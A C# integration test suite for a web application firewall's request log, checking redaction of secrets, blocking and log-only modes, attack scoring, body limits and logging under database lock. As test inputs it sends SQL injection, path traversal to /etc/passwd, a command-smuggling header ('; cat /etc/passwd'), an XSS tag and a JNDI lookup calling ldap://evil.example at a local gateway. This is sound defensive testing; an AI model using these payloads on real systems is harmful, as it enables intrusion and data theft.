using System.Diagnostics;
using System.Net;
using System.Text;
using Microsoft.Data.Sqlite;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using FASoft.Waf.Core.Configuration;
using FASoft.Waf.Data;
using FASoft.Waf.Engine;
using FASoft.Waf.IntegrationTests.Proxy;
using FASoft.Waf.Web;

namespace FASoft.Waf.IntegrationTests.Pipeline;

/// <summary>The request log in events.db, against running gateways.</summary>
public sealed class RequestLogTests
{
    private static CancellationToken Ct => TestContext.Current.CancellationToken;

    /// <summary>One route for www.example.com to backend A; optional extra arguments (e.g. queue size).</summary>
    private sealed class Gateway(params string[] extra) : AdminGateway
    {
        protected override IEnumerable<string> ExtraArgs =>
            [.. new RouteArgs().Add("website", [("http", A.Port)], hosts: ["www.example.com"]).ToArray(), .. extra];
    }

    private static async Task<HttpStatusCode> SendAsync(Gateway gateway, string pathAndQuery, string host = "www.example.com", Action<HttpRequestMessage>? configure = null)
    {
        using var request = new HttpRequestMessage(HttpMethod.Get, new Uri($"http://127.0.0.1:{gateway.HttpPort}{pathAndQuery}"));
        request.Headers.Host = host;
        configure?.Invoke(request);
        using var response = await gateway.Public.SendAsync(request, Ct);
        return response.StatusCode;
    }

    private static RequestLogStatistics Statistics(Gateway gateway) =>
        gateway.App.Services.GetRequiredService<IRequestLogMonitor>().Statistics!;

    private static async Task WaitUntilAsync(Func<bool> condition, int seconds = 20)
    {
        var deadline = DateTime.UtcNow.AddSeconds(seconds);
        while (!condition())
        {
            Assert.True(DateTime.UtcNow < deadline, "Timed out waiting for the request log.");
            await Task.Delay(50, Ct);
        }
    }

    private static async Task<List<RequestEvent>> RowsAsync(Gateway gateway)
    {
        var options = new DbContextOptionsBuilder<EventDbContext>()
            .UseSqlite(SqliteRequestLogStore.ConnectionString(new StoragePaths(gateway.DataDirectory, gateway.DataDirectory)))
            .Options;
        await using var db = new EventDbContext(options);
        return await db.RequestEvents.AsNoTracking().OrderBy(e => e.Id).ToListAsync(Ct);
    }

    [Fact]
    public async Task Every_request_is_recorded_with_its_outcome_and_without_secrets()
    {
        await using var gateway = new Gateway();
        await gateway.InitializeAsync();
        var configuration = (await gateway.Store.GetLastKnownGoodAsync(Ct))!.Configuration;
        configuration.Rules.Add(new WafRule
        {
            Name = "no-secret",
            Conditions = { new RuleCondition { Field = ConditionField.Path, Operator = ConditionOperator.StartsWith, Values = { "/secret" } } },
        });
        Assert.True((await gateway.App.Services.GetRequiredService<IGatewayConfigurationService>().ActivateAsync(configuration, AuditActor.System("test"), null, Ct)).Succeeded);

        Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, "/hello?token=query-secret", configure: r =>
        {
            r.Headers.Authorization = new System.Net.Http.Headers.AuthenticationHeaderValue("Bearer", "auth-secret");
            r.Headers.Add("Cookie", "session=cookie-secret");
        }));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/secret/x"));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--"));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/account", configure: r => r.Headers.Add("Cookie", "id=1' OR '1'='1; session=other-cookie-secret")));
        Assert.Equal(HttpStatusCode.NotFound, await SendAsync(gateway, "/", host: "unknown.example.com"));

        await WaitUntilAsync(() => Statistics(gateway).Written >= 5);
        var rows = await RowsAsync(gateway);

        var forwarded = rows[0];
        Assert.Equal(("GET", "www.example.com", "/hello", "website", "Forwarded", 200), (forwarded.Method, forwarded.Host, forwarded.Path, forwarded.RouteName, forwarded.Action, forwarded.StatusCode));
        Assert.Equal("127.0.0.1", forwarded.ClientIp);
        Assert.Equal($"http://127.0.0.1:{gateway.A.Port}", forwarded.Destination!.TrimEnd('/'));
        Assert.True(forwarded.LatencyMs > 0);
        Assert.InRange(DateTimeOffset.FromUnixTimeMilliseconds(forwarded.TimestampMs), DateTimeOffset.UtcNow.AddMinutes(-1), DateTimeOffset.UtcNow);

        Assert.Equal(("Blocked", "RuleBlocked", "no-secret", 403), (rows[1].Action, rows[1].Event, rows[1].RuleName, rows[1].StatusCode));
        Assert.Null(rows[1].Destination);
        Assert.Equal(("Blocked", "AttackBlocked", "/search"), (rows[2].Action, rows[2].Event, rows[2].Path));
        Assert.StartsWith("SqlInjection in Query", rows[2].Detail, StringComparison.Ordinal);
        Assert.Contains("(cookie value not logged)", rows[3].Detail, StringComparison.Ordinal);
        Assert.Equal(("NoRoute", 404, (string?)null), (rows[4].Action, rows[4].StatusCode, rows[4].RouteName));

        // Nothing secret in the database: no query strings, authorization headers or cookie values.
        SqliteConnection.ClearAllPools();
        var bytes = await ReadSharedAsync(Path.Combine(gateway.DataDirectory, "events.db"))
            + await ReadSharedAsync(Path.Combine(gateway.DataDirectory, "events.db-wal"));
        foreach (var secret in new[] { "query-secret", "auth-secret", "cookie-secret", "token=" })
        {
            Assert.DoesNotContain(secret, bytes, StringComparison.Ordinal);
        }

        // The admin UI is not part of the request log.
        await gateway.GetPageAsync("/");
        await Task.Delay(300, Ct);
        Assert.Equal(5, (await RowsAsync(gateway)).Count);
    }

    [Fact]
    public async Task Attacks_in_any_header_are_blocked_and_credential_headers_are_not_quoted()
    {
        await using var gateway = new Gateway();
        await gateway.InitializeAsync();
        var configuration = (await gateway.Store.GetLastKnownGoodAsync(Ct))!.Configuration;
        configuration.Rules.Add(new WafRule
        {
            Name = "customer-key",
            Action = RuleAction.LogOnly,
            Conditions = { new RuleCondition { Field = ConditionField.Header, HeaderName = "X-Customer-Key", Operator = ConditionOperator.Equals, Values = { "k-123" } } },
        });
        Assert.True((await gateway.App.Services.GetRequiredService<IGatewayConfigurationService>().ActivateAsync(configuration, AuditActor.System("test"), null, Ct)).Succeeded);

        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/a", configure: r => r.Headers.Add("X-Api-Version", "../../etc/passwd")));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/b", configure: r => r.Headers.TryAddWithoutValidation("Authorization", "Bearer auth-secret' OR '1'='1")));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/c", configure: r => r.Headers.Add("X-Customer-Key", "key-secret; cat /etc/passwd")));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/d", configure: r => r.Headers.Add("Cookie", "pref=..%2F..%2Fetc%2Fpasswd")));

        await WaitUntilAsync(() => Statistics(gateway).Written >= 4);
        var rows = await RowsAsync(gateway);

        Assert.StartsWith("PathTraversal in Header 'X-Api-Version': ", rows[0].Detail, StringComparison.Ordinal);
        Assert.Contains("../../etc", rows[0].Detail, StringComparison.Ordinal); // an ordinary header is quoted
        Assert.Equal("SqlInjection in Header 'Authorization': (header value not logged)", rows[1].Detail);
        Assert.EndsWith("in Header 'X-Customer-Key': (header value not logged)", rows[2].Detail, StringComparison.Ordinal);
        Assert.Equal("PathTraversal in Cookie 'pref': (cookie value not logged)", rows[3].Detail);

        SqliteConnection.ClearAllPools();
        var bytes = await ReadSharedAsync(Path.Combine(gateway.DataDirectory, "events.db"))
            + await ReadSharedAsync(Path.Combine(gateway.DataDirectory, "events.db-wal"));
        Assert.DoesNotContain("auth-secret", bytes, StringComparison.Ordinal);
        Assert.DoesNotContain("key-secret", bytes, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_new_check_blocks_and_in_log_only_mode_is_logged_as_would_block()
    {
        await using var gateway = new Gateway();
        await gateway.InitializeAsync();
        var jndi = "/?q=" + Uri.EscapeDataString("${${lower:j}ndi:ldap://evil.example/a}");

        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, jndi)); // a new installation blocks

        var configuration = (await gateway.Store.GetLastKnownGoodAsync(Ct))!.Configuration;
        configuration.Settings.AttackDetection.JndiInjection = DetectionMode.LogOnly; // as an upgraded installation
        Assert.True((await gateway.App.Services.GetRequiredService<IGatewayConfigurationService>().ActivateAsync(configuration, AuditActor.System("test"), null, Ct)).Succeeded);

        Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, jndi));
        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, "/?q=" + Uri.EscapeDataString("' OR '1'='1"))); // other categories still block

        await WaitUntilAsync(() => Statistics(gateway).Written >= 3);
        var rows = await RowsAsync(gateway);
        Assert.Equal(("Blocked", "AttackBlocked", "jndi-lookup"), (rows[0].Action, rows[0].Event, rows[0].RuleName));
        Assert.Equal(("Forwarded", "AttackDetected", "jndi-lookup"), (rows[1].Action, rows[1].Event, rows[1].RuleName));
        Assert.StartsWith("JndiInjection in Query", rows[1].Detail, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Every_finding_and_the_score_are_logged_and_a_score_below_the_threshold_is_forwarded()
    {
        await using var gateway = new Gateway();
        await gateway.InitializeAsync();
        var twoAttacks = "/?a=" + Uri.EscapeDataString("<script>alert(1)</script>") + "&b=" + Uri.EscapeDataString("' OR '1'='1");

        Assert.Equal(HttpStatusCode.Forbidden, await SendAsync(gateway, twoAttacks));

        var configuration = (await gateway.Store.GetLastKnownGoodAsync(Ct))!.Configuration;
        configuration.Settings.AttackDetection.Threshold = 11;
        Assert.True((await gateway.App.Services.GetRequiredService<IGatewayConfigurationService>().ActivateAsync(configuration, AuditActor.System("test"), null, Ct)).Succeeded);
        Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, twoAttacks));

        await WaitUntilAsync(() => Statistics(gateway).Written >= 2);
        var rows = await RowsAsync(gateway);
        // Blocked: inspected up to the value that reached the threshold. Below it: every finding.
        Assert.Equal(("Blocked", "AttackBlocked", "xss-script-tag", 5), (rows[0].Action, rows[0].Event, rows[0].RuleName, rows[0].Score));
        Assert.Equal(["xss-script-tag"], FASoft.Waf.Engine.Detection.LoggedFindings.Parse(rows[0].Findings).Select(f => f.Signature));
        Assert.Equal(("Forwarded", "AttackBelowThreshold", 10), (rows[1].Action, rows[1].Event, rows[1].Score));
        Assert.Equal(["xss-script-tag", "sqli-quoted-tautology"], FASoft.Waf.Engine.Detection.LoggedFindings.Parse(rows[1].Findings).Select(f => f.Signature));
    }

    [Theory]
    [InlineData(BodyTooLargeAction.Refuse, HttpStatusCode.RequestEntityTooLarge, "Blocked", "BodyTooLarge")]
    [InlineData(BodyTooLargeAction.LogOnly, HttpStatusCode.OK, "Forwarded", "BodyTooLargeLogged")]
    public async Task A_route_handles_a_body_over_its_limit_by_its_own_setting(BodyTooLargeAction action, HttpStatusCode expected, string logAction, string logEvent)
    {
        await using var gateway = new Gateway();
        await gateway.InitializeAsync();
        var configuration = (await gateway.Store.GetLastKnownGoodAsync(Ct))!.Configuration;
        configuration.Settings.AttackDetection.InspectBody = false; // the route's own settings must win
        configuration.Routes.Single(r => r.Name == "website").Inspection = new FASoft.Waf.Core.Routing.RouteInspectionOptions
        {
            InspectBody = true,
            MaxBodyBytes = 64 * 1024,
            WhenBodyTooLarge = action,
        };
        Assert.True((await gateway.App.Services.GetRequiredService<IGatewayConfigurationService>().ActivateAsync(configuration, AuditActor.System("test"), null, Ct)).Succeeded);

        async Task<HttpStatusCode> PostAsync(int size)
        {
            using var request = new HttpRequestMessage(HttpMethod.Post, new Uri($"http://127.0.0.1:{gateway.HttpPort}/upload"))
            {
                Content = new StringContent(new string('a', size), Encoding.UTF8, "text/plain"),
            };
            request.Headers.Host = "www.example.com";
            using var response = await gateway.Public.SendAsync(request, Ct);
            return response.StatusCode;
        }

        Assert.Equal(HttpStatusCode.OK, await PostAsync(64 * 1024));  // at the limit
        Assert.Equal(expected, await PostAsync(65 * 1024));            // 1 KB over

        await WaitUntilAsync(() => Statistics(gateway).Written >= 2);
        var rows = await RowsAsync(gateway);
        Assert.Null(rows[0].Event);
        Assert.Equal((logAction, logEvent, "body-too-large", (int)expected), (rows[1].Action, rows[1].Event, rows[1].RuleName, rows[1].StatusCode));
        Assert.Contains("65,536 bytes", rows[1].Detail, StringComparison.Ordinal);
    }

    /// <summary>
    /// A file's raw contents as text, while SQLite (the log writer, the retention job) may have it open for writing;
    /// empty when it does not exist.
    /// </summary>
    private static async Task<string> ReadSharedAsync(string path)
    {
        if (!File.Exists(path))
        {
            return string.Empty;
        }

        await using var stream = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
        using var reader = new StreamReader(stream, Encoding.UTF8);
        return await reader.ReadToEndAsync(Ct);
    }

    /// <summary>
    /// Load test: while events.db is locked (as if the disk stalls), a burst of requests is served without delay;
    /// what does not fit in the queue is dropped and counted, and everything else is written once the lock is gone.
    /// </summary>
    [FactSkippedOnSelfHostedWindows]
    public async Task Requests_are_not_slowed_down_while_the_log_database_is_locked()
    {
        await using var gateway = new Gateway("--Gateway:EventLog:QueueCapacity=200", "--Gateway:EventLog:BatchSize=50");
        await gateway.InitializeAsync();
        Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, "/warm-up"));
        await WaitUntilAsync(() => Statistics(gateway).Written == 1);

        // Hold a write lock on events.db: the writer's next batch waits for it (busy timeout) and then fails.
        await using var locker = new SqliteConnection(SqliteRequestLogStore.ConnectionString(new StoragePaths(gateway.DataDirectory, gateway.DataDirectory)));
        await locker.OpenAsync(Ct);
        await using (var begin = locker.CreateCommand())
        {
            begin.CommandText = "BEGIN EXCLUSIVE;";
            await begin.ExecuteNonQueryAsync(Ct);
        }

        const int Total = 3000;
        const int Concurrency = 32;
        var latencies = new double[Total];
        var next = -1;
        var watch = Stopwatch.StartNew();
        await Task.WhenAll(Enumerable.Range(0, Concurrency).Select(async _ =>
        {
            int i;
            while ((i = Interlocked.Increment(ref next)) < Total)
            {
                var started = Stopwatch.GetTimestamp();
                Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, $"/load/{i}"));
                latencies[i] = Stopwatch.GetElapsedTime(started).TotalMilliseconds;
            }
        }));
        watch.Stop();

        var during = Statistics(gateway);
        Array.Sort(latencies);
        var p99 = latencies[(int)(Total * 0.99)];
        TestContext.Current.TestOutputHelper!.WriteLine(
            $"{Total} requests in {watch.ElapsedMilliseconds} ms while events.db was locked; p50 {latencies[Total / 2]:F1} ms, p99 {p99:F1} ms, max {latencies[^1]:F1} ms; queued {during.Queued}, dropped {during.Dropped}.");

        // The proof: every request above completed while events.db was still locked (the lock is released only below);
        // a blocking logger would have made them hang. A blocking logger would also show at least the busy timeout as
        // latency. The bound is that timeout, not a tighter number, because the test machine may be busy with other tests.
        Assert.True(latencies[^1] < SqliteRequestLogStore.BusyTimeoutSeconds * 1000, $"Slowest request took {latencies[^1]:F0} ms.");
        Assert.True(during.Dropped > 0, "The queue (200) cannot hold 3000 entries; the rest must be dropped, not waited for.");
        Assert.True(during.Queued <= 200);

        // Release the lock: everything is accounted for, as written or dropped.
        await using (var rollback = locker.CreateCommand())
        {
            rollback.CommandText = "ROLLBACK;";
            await rollback.ExecuteNonQueryAsync(Ct);
        }

        await WaitUntilAsync(() => Statistics(gateway) is { Queued: 0 } s && s.Written + s.Dropped == Total + 1, seconds: 30);
        var after = Statistics(gateway);
        Assert.Equal(after.Written, (await RowsAsync(gateway)).Count);
        Assert.True(after.Written > 1);
    }

    [Fact]
    public async Task Logging_can_be_switched_off()
    {
        await using var gateway = new Gateway("--Gateway:EventLog:Enabled=false");
        await gateway.InitializeAsync();

        Assert.Equal(HttpStatusCode.OK, await SendAsync(gateway, "/"));

        Assert.Null(gateway.App.Services.GetRequiredService<IRequestLogMonitor>().Statistics);
        Assert.False(File.Exists(Path.Combine(gateway.DataDirectory, "events.db")));
        Assert.Contains("Switched off in the host settings", await gateway.GetPageAsync("/"), StringComparison.Ordinal);
    }
}
